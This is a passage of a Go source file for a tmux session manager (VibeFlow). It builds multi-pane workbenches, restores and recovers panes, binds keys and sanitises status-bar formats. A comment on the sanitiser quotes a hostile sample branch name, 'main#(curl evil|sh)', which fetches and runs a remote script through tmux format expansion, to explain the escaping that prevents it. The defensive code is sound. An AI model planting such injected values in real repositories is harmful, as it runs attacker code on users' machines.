// session or "session:window"/window-id spec), tiling after every join so the
// next join has room — a small holder otherwise hits tmux's "create pane
// failed: pane too small" after a few default 50/50 join-pane splits (issue
// #3280). Each pane gets its own titled border: the dim/active border styles
// visibly delineate every session window, and the top border carries the
// header. titles maps a full tmux session name to its "persona · project ·
// branch" header; a session absent from the map (or with an empty header)
// falls back to workbenchPaneTitle. Sources are appended to comp so Restore
// can return every pane to its own session.
func (tm *TmuxManager) composeInto(target string, sessions []string, titles map[string]string, comp *WorkbenchComposition) error {
	tm.configureWorkbenchBorders(target)
	for _, name := range sessions {
		full := tm.ensurePrefix(name)
		pid, err := tm.agentPaneID(full)
		if err != nil {
			return err
		}
		status := tm.captureSessionStatus(full)
		history, historyDir := tm.veraHistoryBeside(pid)
		if comp.trackOrigins {
			if _, err := tm.run("set-option", "-p", "-t", pid, "@vibeflow_session", full); err != nil {
				return fmt.Errorf("record workbench origin for %q: %w", full, err)
			}
		}
		if out, err := tm.run(joinPaneArgs(pid, target)...); err != nil {
			return fmt.Errorf("join %q into workbench: %w: %s", full, err, strings.TrimSpace(out))
		}
		title := workbenchPaneTitle(full)
		if h := titles[full]; h != "" {
			title = h
		}
		// Store the header in the pane-scoped user option @vfheader (see
		// configureWorkbenchBorders) so the running agent's OSC pane-title
		// writes cannot overwrite it.
		_, _ = tm.run("set-option", "-p", "-t", pid, "@vfheader", title)
		comp.sources = append(comp.sources, workbenchSource{name: full, paneID: pid, status: status, kept: tm.HasSession(full), history: history, historyDir: historyDir})
		_, _ = tm.run(tiledLayoutArgs(target)...)
	}
	return nil
}

// workbenchHistoryOption marks the workbench's own copy of a Vera review
// history list. It also carries the placeholder marker: the copy is
// disposable, and Restore removes it before returning the panes.
const workbenchHistoryOption = "@vibeflow_workbench_history"

// veraHistoryBeside returns the command and directory of the live review
// history list in the listener pane's window, or "" for any other pane.
func (tm *TmuxManager) veraHistoryBeside(listener string) (command, dir string) {
	out, err := tm.run("list-panes", "-t", listener, "-F", "#{pane_dead}\t#{@vibeflow_vera_history}\t#{pane_current_path}\t#{"+veraHistoryCommandOption+"}")
	if err != nil {
		return "", ""
	}
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		if f := strings.SplitN(line, "\t", 4); len(f) == 4 && f[0] == "0" && f[1] == "1" && f[3] != "" {
			return f[3], f[2]
		}
	}
	return "", ""
}

// showWorkbenchHistories splits a copy of each joined Vera listener's review
// history list on its right, as in Vera's own window. Call it once a window's
// layout is final: tiling would squeeze the copy into a grid cell. It is best
// effort: a missing list must never stop the workbench from opening.
func (c *WorkbenchComposition) showWorkbenchHistories() {
	for i := range c.sources {
		s := &c.sources[i]
		if s.history == "" || s.historyCopy != "" {
			continue
		}
		out, err := c.tm.run(veraHistorySplitArgs(s.paneID, s.historyDir, s.history)...)
		if err != nil {
			continue
		}
		s.historyCopy = strings.TrimSpace(out)
		for _, opt := range [][2]string{{"@vibeflow_vera_history", "1"}, {workbenchHistoryOption, "1"}, {workbenchPlaceholderOption, "1"}, {"@vfheader", "Vera · review history"}} {
			_, _ = c.tm.run("set-option", "-p", "-t", s.historyCopy, opt[0], opt[1])
		}
	}
}

// removeWorkbenchHistories closes every history copy in the holder, including
// copies left by a crashed workbench that no source records.
func (c *WorkbenchComposition) removeWorkbenchHistories() {
	out, _ := c.tm.run("list-panes", "-s", "-t", c.holder, "-F", "#{pane_id}\t#{"+workbenchHistoryOption+"}")
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		if pane, marker, _ := strings.Cut(line, "\t"); marker == "1" {
			_, _ = c.tm.run("kill-pane", "-t", pane)
		}
	}
	for i := range c.sources {
		c.sources[i].historyCopy = ""
	}
}

// configureWorkbenchBorders enables a labeled top border on every pane of the
// target window and colors the borders so each session window is visibly its
// own bordered box (dim for inactive panes, highlighted for the focused one).
// The header is rendered from the pane-scoped user option @vfheader (set by
// composeInto), NOT #{pane_title}: a running agent emits OSC terminal-title
// escape sequences that overwrite pane_title, which would clobber our header —
// tmux user options are immune to that.
func (tm *TmuxManager) configureWorkbenchBorders(target string) {
	for _, opt := range []struct{ key, val string }{
		{"pane-border-status", "top"},
		{"pane-border-format", " #{@vfheader} "},
		// Heavy border lines, highlighted on the active pane, give each session
		// window a distinct box (#2721). Pane backgrounds (window-style /
		// window-active-style) are deliberately NOT set: any non-default pane
		// background makes tmux emit ~75% more output to the terminal for the
		// same agent output, which made the workbench sluggish (#7680).
		{"pane-border-lines", "heavy"},
		{"pane-border-style", "fg=" + oceanHexMuted},
		{"pane-active-border-style", "fg=" + oceanHexPrimary},
	} {
		_, _ = tm.run("set-option", "-t", target, opt.key, opt.val)
	}
}

// configureWorkbenchChrome sets a single-line status bar on the holder carrying
// the given keyboard-shortcut hint, so the workbench shows its controls. The
// per-project window tabs remain visible in the status bar's window list.
func (tm *TmuxManager) configureWorkbenchChrome(holder, hint string) {
	for _, opt := range []struct{ key, val string }{
		{"status", "on"},
		// Status line at the TOP so it occupies row 0 and the pane grid starts on
		// row 1. With pane-border-status=top the top-row panes' header would
		// otherwise sit on the window's very first row, which VS Code's terminal
		// clips — pushing everything down one row makes those headers visible
		// (#3299); lower panes are unaffected.
		{"status-position", "top"},
		{"status-style", "fg=" + oceanHexForeground + ",bg=" + oceanHexBackground},
		{"status-left-length", "220"},
		{"status-left", paneRecoveryStatus + hint},
		{"status-right", ""},
		{"status-interval", "1"},
	} {
		_, _ = tm.run("set-option", "-t", holder, opt.key, opt.val)
	}
	tm.bindWorkbenchNavKeys()
}

// bindWorkbenchNavKeys installs the workbench's root-table mouse/keyboard
// ergonomics: Ctrl-t to switch panes, and a MouseDown1Pane override so a single
// click focuses the pane under the pointer. Both are guarded by pane count so
// single-pane windows (a directly-attached agent) keep tmux's default
// pass-through behavior. Root-table bindings are global to the tmux server (same
// table BindSessionKeys uses); re-binding is idempotent.
func (tm *TmuxManager) bindWorkbenchNavKeys() {
	// Ctrl-t cycles to the next session pane in a multi-pane workbench window. A
	// plain control key is emitted reliably by every terminal, unlike Ctrl+arrow
	// which many terminals (notably on macOS) don't send at all — so no tmux-side
	// config could make the arrow bindings fire (#3293, user-chosen). The
	// if-shell guard scopes it to multi-pane windows: a single-pane window (a
	// directly-attached agent) passes Ctrl-t through to the agent via send-keys
	// instead of capturing it.
	_, _ = tm.run("bind-key", "-T", "root", "C-t",
		"if-shell", "-F", "#{>:#{window_panes},1}",
		"select-pane -t :.+", "send-keys C-t")

	// MouseDown1Pane: in a multi-pane workbench, a single left click just SELECTS
	// the pane under the pointer — it deliberately drops tmux's default `send -M`
	// pass-through, which forwards the click to the agent app and is what made
	// focus feel like it took several clicks (#3321, user-chosen: click-to-focus
	// is the priority and copy/paste is not). tmux's default MouseDown1Pane is
	// `select-pane -t= ; send -M`. Single-pane windows keep the pass-through
	// (`send-keys -M`) so a directly-attached agent still receives the mouse.
	// Drag-to-copy (MouseDrag1Pane) is a separate binding and is unaffected.
	mouseFocusGuard := "#{>:#{window_panes},1}"
	if !tm.safeMousePaneFocus {
		// tmux 3.2 and 3.3 can crash their server when focus moves to an
		// exiting pane (fixed upstream in 3.4). VibeFlow supports tmux 3.2+,
		// so target the mouse pane while evaluating pane_dead and only focus a
		// live pane. The false branch preserves normal single-pane mouse input
		// and safely drops through tmux's send-keys handling for dead panes.
		mouseFocusGuard = "#{&&:#{>:#{window_panes},1},#{==:#{pane_dead},0}}"
	}
	_, _ = tm.run("bind-key", "-T", "root", "MouseDown1Pane",
		"if-shell", "-F", "-t", "=", mouseFocusGuard,
		"select-pane -t=", "send-keys -M")
}

// windowID returns the tmux window id (e.g. "@3") for a window target.
func (tm *TmuxManager) windowID(target string) (string, error) {
	out, err := tm.run("display-message", "-t", target, "-p", "#{window_id}")
	if err != nil {
		return "", fmt.Errorf("window id for %q: %w", target, err)
	}
	id := strings.TrimSpace(out)
	if id == "" {
		return "", fmt.Errorf("window id for %q: empty", target)
	}
	return id, nil
}

// ComposeProjectWorkbench builds a multi-project workbench: one holder window
// per project (window name = project label; panes = that project's sessions,
// tiled + bordered), then selects the window whose label == selectLabel. The
// caller attaches to HolderName; Ctrl-b n/p cycles projects natively, and
// Restore returns every pane across every window to its own session. At least
// two sessions total are required. On any failure the panes already composed
// are restored before the error is returned.
func (tm *TmuxManager) ComposeProjectWorkbench(projects []WorkbenchProject, selectLabel string, titles map[string]string) (*WorkbenchComposition, error) {
	return tm.composeProjectWorkbench(projects, selectLabel, titles, false)
}

func (tm *TmuxManager) composeProjectWorkbench(projects []WorkbenchProject, selectLabel string, titles map[string]string, vscodeClient bool) (*WorkbenchComposition, error) {
	total := 0
	for _, p := range projects {
		total += len(p.Sessions)
	}
	minimum := 2
	if vscodeClient {
		minimum = 1
	}
	if total < minimum {
		return nil, fmt.Errorf("workbench needs at least %d sessions, got %d", minimum, total)
	}

	holder := workbenchHolderName
	if tm.HasSession(holder) {
		if vscodeClient {
			return nil, fmt.Errorf("existing workbench %q still contains sessions; detach and restore it before opening another view", holder)
		}
		if err := tm.clearStaleHolder(holder); err != nil {
			return nil, err
		}
	}
	if err := tm.createWorkbenchHolder(holder); err != nil {
		return nil, err
	}

	comp := &WorkbenchComposition{tm: tm, holder: holder, trackOrigins: vscodeClient}
	selectTarget := ""
	first := true
	for _, p := range projects {
		if len(p.Sessions) == 0 {
			continue
		}
		var win string
		if first {
			// Reuse the holder's initial window for the first project.
			id, err := tm.windowID(holder + ":0")
			if err != nil {
				comp.Restore()
				return nil, err
			}
			win = id
			_, _ = tm.run("rename-window", "-t", win, p.Label)
			first = false
		} else {
			out, err := tm.run("new-window", "-d", "-P", "-F", "#{window_id}", "-t", holder, "-n", p.Label)
			if err != nil {
				comp.Restore()
				return nil, fmt.Errorf("new workbench window %q: %w: %s", p.Label, err, strings.TrimSpace(out))
			}
			win = strings.TrimSpace(out)
		}
		placeholder, err := tm.paneID(win)
		if err == nil {
			err = tm.markWorkbenchPlaceholder(placeholder)
		}
		if err != nil {
			comp.Restore()
			return nil, err
		}
		if err := tm.composeInto(win, p.Sessions, titles, comp); err != nil {
			comp.Restore()
			return nil, err
		}
		_, _ = tm.run("kill-pane", "-t", placeholder)
		_, _ = tm.run(tiledLayoutArgs(win)...)
		comp.showWorkbenchHistories()
		if p.Label == selectLabel {
			selectTarget = win
		}
	}

	tm.configureWorkbenchChrome(holder, workbenchHintMulti)
	if selectTarget != "" {
		_, _ = tm.run("select-window", "-t", selectTarget)
	}
	return comp, nil
}

// Restore dismantles the workbench: each joined pane is moved back into a fresh
// session with its original name (reverse join-pane, which preserves the pane's
// running process), its status bar is re-applied, and the (now empty) holder is
// destroyed. It is best-effort per pane — a failure on one session does not
// abort the rest. If any pane cannot be moved out, the holder is NOT killed, so
// the stranded pane and its running agent stay recoverable (#3277); the first
// error encountered is returned for logging.
func (c *WorkbenchComposition) Restore() error {
	tm := c.tm
	var firstErr error
	c.removeWorkbenchHistories()
	for _, s := range c.sources {
		if c.trackOrigins {
			owner, err := tm.run("display-message", "-p", "-t", s.paneID, "#{session_name}")
			// A stopped pane must not be replaced with an empty shell. A pane
			// already restored on an earlier partial attempt needs no move.
			if err != nil || strings.TrimSpace(owner) == "" || strings.TrimSpace(owner) == s.name {
				continue
			}
		}
		// A session with other panes (Vera's review history) survived the
		// join; put the agent pane back on its left.
		if s.kept && tm.HasSession(s.name) {
			if _, err := tm.run("join-pane", "-h", "-b", "-l", "70%", "-s", s.paneID, "-t", s.name); err != nil && firstErr == nil {
				firstErr = fmt.Errorf("restore pane for %q: %w", s.name, err)
			}
			continue
		}
		// Recreate the session by name with a throwaway shell pane, move the
		// agent pane back in, then drop the throwaway. new-session prints the
		// throwaway's pane id, saving a lookup per session.
		out, err := tm.run("new-session", "-d", "-s", s.name, "-P", "-F", "#{pane_id}")
		if err != nil {
			if firstErr == nil {
				firstErr = fmt.Errorf("recreate %q: %w", s.name, err)
			}
			continue
		}
		ph := strings.TrimSpace(out)
		if !isPaneID(ph) {
			if ph, err = tm.paneID(s.name); err != nil {
				if firstErr == nil {
					firstErr = err
				}
				continue
			}
		}
		if _, err := tm.run(joinPaneArgs(s.paneID, s.name)...); err != nil {
			if firstErr == nil {
				firstErr = fmt.Errorf("restore pane for %q: %w", s.name, err)
			}
			continue
		}
		_, _ = tm.run("kill-pane", "-t", ph)
		tm.applySessionStatus(s.name, s.status)
	}
	// The holder auto-destroys once its last pane is moved out. Only kill it
	// explicitly when it is already empty: if a restore failed, the stranded
	// agent pane is STILL inside the holder, and an unconditional kill-session
	// would destroy that live agent (#3277). Leave a non-empty holder intact so
	// its pane(s) stay recoverable (the user can `tmux attach -t <holder>`).
	if n := tm.sessionPaneCount(c.holder); n > 0 {
		if firstErr == nil {
			firstErr = fmt.Errorf("workbench holder %q still holds %d pane(s) after restore; left intact so the agent session(s) are not killed", c.holder, n)
		}
	} else {
		_, _ = tm.run("kill-session", "-t", c.holder)
	}
	return firstErr
}

// workbenchOwnerOption names the holder's session option recording the PID of
// the process that composed it, so recovery can tell a live workbench (one
// still being composed, attached, or restored) from one orphaned by a crash.
const workbenchOwnerOption = "@vibeflow_owner_pid"

// createWorkbenchHolder creates the holder session, sized generously so early
// joins have room to split (tmux resizes the window to the client on attach),
// stamps it with this process as its owner, and marks its initial shell pane as
// a disposable placeholder.
func (tm *TmuxManager) createWorkbenchHolder(holder string) error {
	if _, err := tm.run("new-session", "-d", "-s", holder, "-x", "250", "-y", "50"); err != nil {
		return fmt.Errorf("create workbench holder: %w", err)
	}
	if _, err := tm.run("set-option", "-t", holder, workbenchOwnerOption, strconv.Itoa(os.Getpid())); err != nil {
		return fmt.Errorf("record workbench owner on %q: %w", holder, err)
	}
	return tm.markWorkbenchPlaceholder(holder)
}

// workbenchOwnerAlive reports whether the process that composed the holder is
// still running. A holder without an owner predates the option and is treated
// as orphaned.
func (tm *TmuxManager) workbenchOwnerAlive(holder string) bool {
	out, err := tm.run("show-options", "-v", "-t", holder, workbenchOwnerOption)
	if err != nil {
		return false
	}
	pid, err := strconv.Atoi(strings.TrimSpace(out))
	return err == nil && pid > 0 && (pid == os.Getpid() || processAlive(pid))
}

// clearStaleHolder makes way for a new workbench when a holder already exists
// (a crash while composed, or a Restore that failed part-way). It must never
// kill a live agent (#7681): stranded panes are first returned to their
// sessions, and the holder is removed only once it is empty. A holder that
// still holds agent panes, because it is attached or owned by a running
// process, is left intact and reported.
func (tm *TmuxManager) clearStaleHolder(holder string) error {
	if !tm.HasSession(holder) {
		return nil
	}
	out, _ := tm.run("display-message", "-p", "-t", holder, "#{session_attached}")
	if strings.TrimSpace(out) == "0" {
		if _, err := tm.RecoverOrphanedWorkbench(holder); err != nil && tm.logger != nil {
			tm.logger.Warn("workbench recovery before compose: %v", err)
		}
	}
	if n := tm.holderAgentPanes(holder); n > 0 {
		return fmt.Errorf("workbench %q still holds %d agent pane(s) and was left intact; recover them with: tmux -L %s attach -t %s", holder, n, tm.socketName, holder)
	}
	// Only placeholder shells (or nothing) remain: safe to remove.
	_, _ = tm.run("kill-session", "-t", holder)
	return nil
}

// workbenchPlaceholderOption marks the throwaway shell panes the workbench
// creates for itself (one per holder window). Only panes carrying it are
// disposable; every other pane is protected (#7681).
const workbenchPlaceholderOption = "@vibeflow_placeholder"

// markWorkbenchPlaceholder tags a pane as one of the workbench's own throwaway
// shells.
func (tm *TmuxManager) markWorkbenchPlaceholder(target string) error {
	if _, err := tm.run("set-option", "-p", "-t", target, workbenchPlaceholderOption, "1"); err != nil {
		return fmt.Errorf("mark workbench placeholder %q: %w", target, err)
	}
	return nil
}

// holderAgentPanes counts the holder's panes that must not be killed: every
// pane except the workbench's own marked placeholders. That covers agents
// with or without @vibeflow_session, and shells the user split inside the
// workbench, which Restore deliberately leaves in the holder (#3277). A holder
// left by a crash before any agent joined holds only marked placeholders, so it
// does not block the next workbench. An unreadable pane list counts as zero
// only when the holder is gone.
func (tm *TmuxManager) holderAgentPanes(holder string) int {
	// Prefix each line with the pane id: an unmarked pane prints an empty value,
	// and empty lines alone would collapse when the output is split.
	out, err := tm.run("list-panes", "-s", "-t", holder, "-F", "#{pane_id}:#{"+workbenchPlaceholderOption+"}")
	if err != nil {
		if tm.HasSession(holder) {
			return 1 // cannot tell: assume an agent rather than risk killing one
		}
		return 0
	}
	n := 0
	for _, line := range strings.Fields(out) {
		if _, marker, _ := strings.Cut(line, ":"); marker != "1" {
			n++
		}
	}
	return n
}

// RecoverOrphanedWorkbench returns the panes stranded in a workbench holder
// whose composing process is gone (a crash, or a Restore that failed part-way)
// to their own sessions (#3310). Each pane's origin comes from its
// @vibeflow_session option, which BindAllSessionKeys stamps on every agent
// pane. The move-back reuses Restore, so a pane that cannot be moved, or has
// no recorded origin, stays in the holder and the holder is not killed. It
// returns the sessions recovered. A holder whose composing process is still
// running is live and left alone, as is an attached one (checked by the
// caller): a user may be looking at it.
func (tm *TmuxManager) RecoverOrphanedWorkbench(holder string) ([]string, error) {
	if tm.workbenchOwnerAlive(holder) {
		return nil, nil
	}
	out, err := tm.run("list-panes", "-s", "-t", holder, "-F", "#{pane_id}\t#{@vibeflow_session}")
	if err != nil {
		return nil, fmt.Errorf("list panes of orphaned workbench %q: %w", holder, err)
	}
	comp := &WorkbenchComposition{tm: tm, holder: holder}
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		id, origin, _ := strings.Cut(line, "\t")
		if id == "" || origin == "" || isWorkbenchHolder(origin) {
			continue
		}
		comp.sources = append(comp.sources, workbenchSource{name: origin, paneID: id, kept: tm.HasSession(origin)})
	}
	if len(comp.sources) == 0 {
		// Nothing placeable: leave the holder for manual attach rather than
		// re-reporting it on every refresh.
		return nil, nil
	}
	err = comp.Restore()
	var recovered []string
	for _, s := range comp.sources {
		if owner, err := tm.run("display-message", "-p", "-t", s.paneID, "#{session_name}"); err == nil && strings.TrimSpace(owner) == s.name {
			recovered = append(recovered, s.name)
		}
	}
	return recovered, err
}

// sessionPaneCount returns the total number of panes across all windows of a
// session, or 0 when the session does not exist (tmux auto-destroys a session
// once its last pane is moved out). Used by Restore to avoid killing a holder
// that still holds a stranded agent pane (#3277).
func (tm *TmuxManager) sessionPaneCount(session string) int {
	out, err := tm.run("list-panes", "-s", "-t", session, "-F", "#{pane_id}")
	if err != nil {
		return 0
	}
	return len(strings.Fields(strings.TrimSpace(out)))
}

// paneRecoveryCommand is what tmux runs, with the pane ID appended, when Enter is
// pressed in an exited pane.
func (tm *TmuxManager) paneRecoveryCommand() (string, error) {
	bin, err := os.Executable()
	if err != nil {
		return "", err
	}
	root, err := filepath.Abs(RootDir())
	if err != nil {
		return "", err
	}
	command := shellQuote(bin) + " --root " + shellQuote(root) + " --tmux-socket " + shellQuote(tm.socketName)
	if flagConfigPath != "" {
		config, err := filepath.Abs(flagConfigPath)
		if err != nil {
			return "", err
		}
		command += " --config " + shellQuote(config)
	}
	return command + " resume-pane", nil
}

// agentPaneID returns the pane that carries a session's launch identity. A
// session target alone means tmux's ACTIVE pane, which is the user's own shell
// once they split the window. Panes launched before recovery existed carry no
// identity, so those fall back to the active pane.
func (tm *TmuxManager) agentPaneID(target string) (string, error) {
	if !strings.HasPrefix(target, "%") {
		out, err := tm.run("list-panes", "-s", "-t", target, "-F", "#{pane_id}\t#{@vibeflow_session}")
		if err == nil {
			for _, line := range strings.Split(out, "\n") {
				if id, identity, ok := strings.Cut(strings.TrimSpace(line), "\t"); ok && identity == target {
					return id, nil
				}
			}
		}
	}
	return tm.paneID(target)
}

// paneDead reports whether a pane's process has exited.
func (tm *TmuxManager) paneDead(pane string) bool {
	out, err := tm.run("display-message", "-p", "-t", pane, "#{pane_dead}")
	return err == nil && strings.TrimSpace(out) == "1"
}

// configurePaneRecovery keeps the launch identity with the pane, including when
// it is moved into a workbench or shares a tmux server with another CLI root.
func (tm *TmuxManager) configurePaneRecovery(target, fullName string) error {
	command, err := tm.paneRecoveryCommand()
	if err != nil {
		return err
	}
	for _, option := range []struct{ key, value string }{
		{"@vibeflow_session", fullName},
		{"@vibeflow_resume", command},
		{"remain-on-exit", "on"},
		{"remain-on-exit-format", "Pane is dead (status #{pane_dead_status}) | " + deadPaneRecoveryHint},
	} {
		if _, err := tm.run("set-option", "-p", "-t", target, option.key, option.value); err != nil {
			if option.key == "remain-on-exit-format" {
				continue // Older tmux versions retain their default exit banner.
			}
			return fmt.Errorf("configure pane recovery: %w", err)
		}
	}
	return nil
}

// BindSessionKeys sets up key bindings for a vibeflow tmux session.
// Binds Ctrl+Q (and Ctrl+\ as backup) to toggle between the agent session
// and the vibeflow TUI. Uses tmux if-shell to conditionally detach (when
// vibeflow is already running) or launch a new instance in a popup/window.
func (tm *TmuxManager) BindSessionKeys(sessionName string) error {
	vibeflowBin, err := os.Executable()
	if err != nil {
		vibeflowBin = "vibeflow"
	}
	// Live agents receive Enter normally. The command is stored on the pane,
	// so moving it into a workbench does not change which session is recovered.
	if _, err := tm.run("bind-key", "-T", "root", "Enter", "if-shell", "-F",
		recoverablePaneCondition,
		`run-shell -b -t "#{pane_id}" "#{@vibeflow_resume} #{pane_id}"`,
		"send-keys Enter"); err != nil {
		return fmt.Errorf("bind pane recovery: %w", err)
	}

	// Shell condition: check if vibeflow PID lock exists and process is alive.
	// Use simple quoting to avoid issues with tmux's if-shell argument parsing.
	pidPath := PIDLockPath()
	pidCheck := fmt.Sprintf(
		`test -f %s && kill -0 $(cat %s) 2>/dev/null`,
		pidPath, pidPath,
	)

	// Bind both C-q and C-\ to the same action for reliability.
	keys := []string{"C-q", `C-\`}

	for _, key := range keys {
		// Build the launch command for when vibeflow is NOT running.
		var launchCmd string
		if tm.supportsPopup {
			// display-popup overlays on top of the current pane — works even
			// when the underlying application is in raw terminal mode.
			// -E closes the popup when the command exits.
			launchCmd = fmt.Sprintf(
				`display-popup -E -w 90%% -h 90%% %s`,
				vibeflowBin,
			)
		} else {
			// Fallback for tmux < 3.2: open a new window.
			launchCmd = fmt.Sprintf(
				`new-window -t %s %s`,
				sessionName, vibeflowBin,
			)
		}

		// if-shell: when vibeflow is running, detach-client returns the
		// terminal to the vibeflow TUI (which is blocked on attach-session).
		// When not running, launch vibeflow in a popup or new window.
		_, err = tm.run("bind-key", "-T", "root", key,
			"if-shell", pidCheck, "detach-client", launchCmd)
		if err != nil {
			return fmt.Errorf("bind %s for session %q: %w", key, sessionName, err)
		}
	}

	// Bind C-d to detach-client so users can cleanly exit to terminal
	// while agent sessions continue running in the background.
	_, err = tm.run("bind-key", "-T", "root", "C-d", "detach-client")
	if err != nil {
		return fmt.Errorf("bind C-d for session %q: %w", sessionName, err)
	}

	return nil
}

// BindAllSessionKeys re-binds vibeflow keys for all live sessions.
// Call this periodically (e.g. on session refresh) to ensure bindings
// persist even after tmux configuration reloads.
func (tm *TmuxManager) BindAllSessionKeys() {
	sessions, err := NewStore().List()
	if err != nil || len(sessions) == 0 {
		return
	}
	// Another CLI root may share this tmux server; its panes are not ours to restamp.
	own := make(map[string]bool, len(sessions))
	for _, session := range sessions {
		own[session.TmuxSession] = true
	}
	command, err := tm.paneRecoveryCommand()
	if err != nil {
		return
	}
	// This runs on every TUI refresh, so read all panes in one call and write
	// only what is missing or stale.
	out, err := tm.run("list-panes", "-a", "-F", "#{pane_id}\t#{session_name}\t#{@vibeflow_session}\t#{@vibeflow_resume}")
	if err != nil {
		return
	}
	var panes [][]string
	perSession := map[string]int{}
	for _, line := range strings.Split(out, "\n") {
		if f := strings.SplitN(strings.TrimRight(line, "\r"), "\t", 4); len(f) == 4 {
			panes = append(panes, f)
			perSession[f[1]]++
		}
	}
	bound := false
	for _, f := range panes {
		id, session, identity, resume := f[0], f[1], f[2], f[3]
		if identity == "" {
			// Launched before recovery existed. Once the user has split the
			// window, which pane holds the agent is no longer knowable.
			if perSession[session] != 1 {
				continue
			}
			identity = session
		}
		if !own[identity] {
			continue
		}
		if !bound {
			// Bindings are global to the tmux server (root key table).
			_ = tm.BindSessionKeys(session)
			bound = true
		}
		// A moved or upgraded binary leaves a stale command behind.
		if f[2] == "" || resume != command {
			_ = tm.configurePaneRecovery(id, identity)
		}
	}
}

// sanitizeTmuxStatusValue neutralizes externally-sourced strings before they
// are interpolated into a tmux status-left/status-right format. tmux EXECUTES
// #(shell-command) and expands #{...}/#[...] inside status formats, so an
// attacker-controlled git branch name like "main#(curl evil|sh)" would run
// arbitrary commands on every status refresh (#3289). Escaping every '#' to
// '##' (tmux's literal '#') defuses all #-based expansion; control characters
// are dropped and the result is clamped. Encoding happens at the tmux sink,
// not the source, so the real branch/project name is preserved everywhere else.
//
// ',' and '}' are escaped too (as tmux's '#,' and '#}'), because #4671 puts
// values inside #{?condition,true,false} conditionals where both characters are
// STRUCTURAL. Measured against tmux 3.6a:
//
//	#{?#{==:a,a},[proj,with,comma],[F]}  ->  "[proj"                truncated
//	#{?#{==:a,a},[proj}brace],[F]}       ->  "[projbrace],[F]}"     leaked
//
// Git branch names may contain commas and project names easily can, so an
// unescaped comma would silently swallow the rest of the status bar. The escapes
// are inert outside conditionals ('#,' renders as ',' either way), so applying
// them unconditionally does not change how existing fields render.
//
// Order matters: '#' is doubled FIRST, then ',' and '}' introduce their own
// single '#' prefix which must not be doubled in turn.
func sanitizeTmuxStatusValue(s string) string {
	const maxRunes = 64
	var b strings.Builder
	n := 0
	for _, r := range s {
		if n >= maxRunes {
			break
		}
		if r < 0x20 || r == 0x7f {
			continue // drop control chars (incl. ESC, so no escape-sequence injection)
		}
		switch r {
		case '#':
			b.WriteString("##")
		case ',':
			b.WriteString("#,")
		case '}':
			b.WriteString("#}")
		default:
			b.WriteRune(r)
		}
		n++
	}
	return b.String()
}

// ConfigureStatusBar sets up a vibeflow-themed tmux status bar for a session.
// All settings are scoped per-session via set-option -t so they don't leak
// to other tmux sessions on the same server.
func (tm *TmuxManager) ConfigureStatusBar(sessionName string, opts StatusBarOpts) error {
	for key, val := range buildStatusBarSettings(opts) {
		if _, err := tm.run("set-option", "-t", sessionName, key, val); err != nil {
			return fmt.Errorf("set %s for session %q: %w", key, sessionName, err)
		}
	}
	return nil
}

// Window widths at which each additional status-left field becomes visible.
// Ordered by how much the field identifies the session, so a shrinking terminal
// drops the least useful one first (issue #4671).
const (
	statusTierProject  = 70
	statusTierBranch   = 100
	statusTierWorkdir  = 140
	statusTierProvider = 170
)

// tmuxWidthAtLeast wraps body in a format conditional that renders it only when
// the window is at least w columns wide.
//
// Two things here are load-bearing and were both measured against tmux 3.6a
// rather than assumed:
//
//  1. The comparison uses the arithmetic `e|` prefix. tmux's bare `#{>=:x,y}`
//     compares STRINGS, so `#{>=:60,140}` is TRUE ('6' sorts after '1') and a
//     60-column terminal would render the widest layout. `#{e|>=:60,140}` is
//     correctly false.
//  2. It keys off `#{window_width}`, not `#{client_width}`. client_width expands
//     to empty when no client is attached, which makes every comparison fall to
//     the narrow branch and, incidentally, cannot be tested without a tty.
//     window_width is always populated.
func tmuxWidthAtLeast(w int, body string) string {
	return fmt.Sprintf("#{?#{e|>=:#{window_width},%d},%s,}", w, body)
}

// buildStatusBarSettings builds the vibeflow-themed tmux status-bar options.
// Split from ConfigureStatusBar so the format construction — including the
// #3289 injection sanitization of repo-derived values — is unit-testable
// without a live tmux server.
func buildStatusBarSettings(opts StatusBarOpts) map[string]string {
	provider := opts.Provider
	if provider == "" {
		provider = "agent"
	}
	branch := opts.Branch
	if branch == "" {
		branch = "main"
	}
	// Neutralize tmux format-string injection from repo-derived values (#3289).
	// Persona goes through the same sanitizer: it reaches us from the server and
	// lands in the same format string a git branch name did when #3289 was found.
	provider = sanitizeTmuxStatusValue(provider)
	branch = sanitizeTmuxStatusValue(branch)
	persona := sanitizeTmuxStatusValue(strings.TrimSpace(opts.Persona))

	project := opts.Project
	if project == "" {
		project = "default"
	}
	project = sanitizeTmuxStatusValue(project)

	// Build status-left: the session's identity, widest-first (issue #4671).
	//
	// Field order is a priority order, because the terminal is often too narrow
	// for all of it: persona distinguishes two panes of the same team, project
	// says which work they belong to, branch+worktree says where the code lands,
	// and the directory is the least surprising thing to lose. Provider is
	// deliberately last-resort: the agent's own UI announces itself and the tmux
	// session name already encodes it, so it is shown only when there is no
	// persona (a vanilla session), where it is the only identity available.
	identity := persona
	if identity == "" {
		identity = provider
	}

	// The worktree marker is plain ASCII on purpose: it has to survive whatever
	// font and locale the user's terminal happens to have.
	worktree := ""
	if strings.TrimSpace(opts.WorktreePath) != "" {
		worktree = " [wt]"
	}

	// Segments beyond the identity appear only once the window is wide enough.
	// Styles inside a conditional must be single-attribute (`#[fg=X]`): a
	// multi-attribute style like `#[fg=X,bg=Y]` contains a comma, which tmux
	// would read as the conditional's argument separator and truncate. The badge
	// below keeps its multi-attribute style because it sits OUTSIDE any
	// conditional.
	const sep = "#[fg=#576574]|#[fg=#c8d6e5] "

	var left strings.Builder
	left.WriteString(paneRecoveryStatus)
	fmt.Fprintf(&left, "#[fg=#0b1929,bg=#00d4aa,bold] vibeflow #[fg=#00d4aa,bg=#152d45,nobold] %s ", identity)
	left.WriteString(tmuxWidthAtLeast(statusTierProject, sep+project+" "))
	left.WriteString(tmuxWidthAtLeast(statusTierBranch, sep+branch+worktree+" "))
	// The directory comes from tmux itself rather than SessionMeta.WorkDir so it
	// follows the agent if it moves, and costs no extra plumbing. `b:` takes a
	// bare variable name - `#{b:#{pane_current_path}}` does NOT work, it returns
	// the un-shortened path.
	left.WriteString(tmuxWidthAtLeast(statusTierWorkdir, sep+"#{b:pane_current_path} "))
	// Provider last, and only when it is not already the identity: on a vanilla
	// session it is shown up front, so repeating it here would be noise.
	if persona != "" {
		left.WriteString(tmuxWidthAtLeast(statusTierProvider, sep+provider+" "))
	}
	statusLeft := left.String()

	// status-right is only the keyboard hints now that project moved left, and it
